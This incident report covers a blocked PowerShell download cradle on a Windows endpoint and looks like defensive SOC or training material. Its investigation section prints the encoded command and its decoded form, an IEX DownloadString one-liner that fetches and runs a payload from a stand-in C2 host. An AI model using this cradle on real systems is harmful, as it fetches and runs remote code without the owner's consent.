# Incident Report: IR-003

| Incident Details | |
| :--- | :--- |
| **Incident ID** | IR-003 |
| **Incident Name** | Encoded PowerShell Download Cradle |
| **Date/Time** | 2023-11-10 11:45:00 UTC |
| **Severity** | High |
| **Status** | Closed - Remediated |

## Executive Summary
Nexora detected the execution of a highly suspicious, base64-encoded PowerShell command on `Win-Endpoint-01`. Investigation utilizing Script Block Logging revealed an attempt to download and execute a payload directly into memory (a fileless attack). The attack was blocked by local EDR policies, but the incident highlighted a need for stricter PowerShell execution policies.

## Initial Alert
- **Rule Triggered:** `Execution: Suspicious PowerShell Encoded Command`
- **Alert ID:** `ALT-10612`
- **Event IDs involved:** `4688` (Process Creation), `4104` (PowerShell Script Block)

## Investigation Process
1. **Analyze Command Line:** Reviewed Event ID 4688. The command line was `powershell.exe -nop -w hidden -enc JABzAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEkATwAuAE0AZQBtAG8AcgB5AFMAdAByAGUAYQBtACgAWwBDAG8AbgB2AGUAcgB0AF0AOgA6AEYAcgBvAG0AQgBhAHMAZQA2ADQAUwB0AHIAaQBuAGcAKAAiAEgA...`
2. **De-obfuscation:** Decoded the base64 string, which translated to: `IEX (New-Object Net.WebClient).DownloadString('http://evil-c2.com/payload.ps1')`
3. **Verify Execution:** Checked Event ID 4104 which automatically logged the de-obfuscated script block.
4. **Network Pivot:** Queried Sysmon Event ID 3 (Network Connection) for `powershell.exe` connecting to `evil-c2.com`. Found a blocked connection.

## Timeline of Events
- **11:45:00 UTC:** Encoded PowerShell command executed by a scheduled task.
- **11:45:01 UTC:** Winlogbeat ships 4688 and 4104 logs to Elasticsearch.
- **11:45:30 UTC:** Nexora SIEM generates alert.
- **11:55:00 UTC:** Analyst decodes payload and identifies C2 domain.
- **12:05:00 UTC:** Confirmed connection was blocked.

## Evidence Collected

### Indicators of Compromise (IOCs)
- **Malicious Domain:** `evil-c2.com`
- **Suspicious Parameters:** `-nop -w hidden -enc`
- **TTP:** `Invoke-Expression (IEX)` used for in-memory execution.

## Root Cause Analysis
The execution originated from a rogue Scheduled Task created by a previous, low-level malware infection that had been partially cleaned, leaving the persistence mechanism intact.

## MITRE ATT&CK Mapping
- **Tactic:** Execution
- **Technique:** [T1059.001](https://attack.mitre.org/techniques/T1059/001/) - Command and Scripting Interpreter: PowerShell

## Containment & Remediation
- **Containment:** Confirmed the payload was not successfully downloaded.
- **Remediation:** Deleted the rogue scheduled task (`WindowsUpdate_Helper`). Implemented AppLocker rules to restrict `powershell.exe` execution for non-administrative users. Enforced `ConstrainedLanguage` mode.

## Final Resolution
System confirmed clean of persistence mechanisms. Defensive posture improved. Incident closed.
